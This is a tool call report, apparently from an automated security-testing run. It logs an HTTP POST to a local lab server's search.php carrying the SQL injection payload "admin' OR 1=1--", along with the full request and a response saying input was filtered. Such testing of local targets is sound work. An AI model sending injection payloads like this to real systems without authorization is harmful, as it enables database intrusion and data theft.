# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_test_or_filter_boundary
- **Call ID**: 3JWqh2lLM4UDSyZs3Xx8AeiE7c2

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: 'username=admin'' OR 1=1-- '
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (277 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 28
Content-Type: application/x-www-form-urlencoded

username=admin%27+OR+1%3D1--
[info] remote 127.0.0.1:8080 is open
[info] dns: 131ns, connect: 153.414µs, server: 2.157121ms, total: 2.605967ms
[info] response: HTTP/1.1 200 OK (body size: 77)
[info] request packet [size:277] saved to /home/djx/yakit-projects/temp/http-request-3485728944.txt
[info] response packet [size:274] saved to /home/djx/yakit-projects/temp/http-response-1985669392.txt
[info] response packet (274 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 03:08:07 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 77

You are connected successfully!<br/> <strong>some item is filtered! </strong>
``````````

## STDERR

(empty)
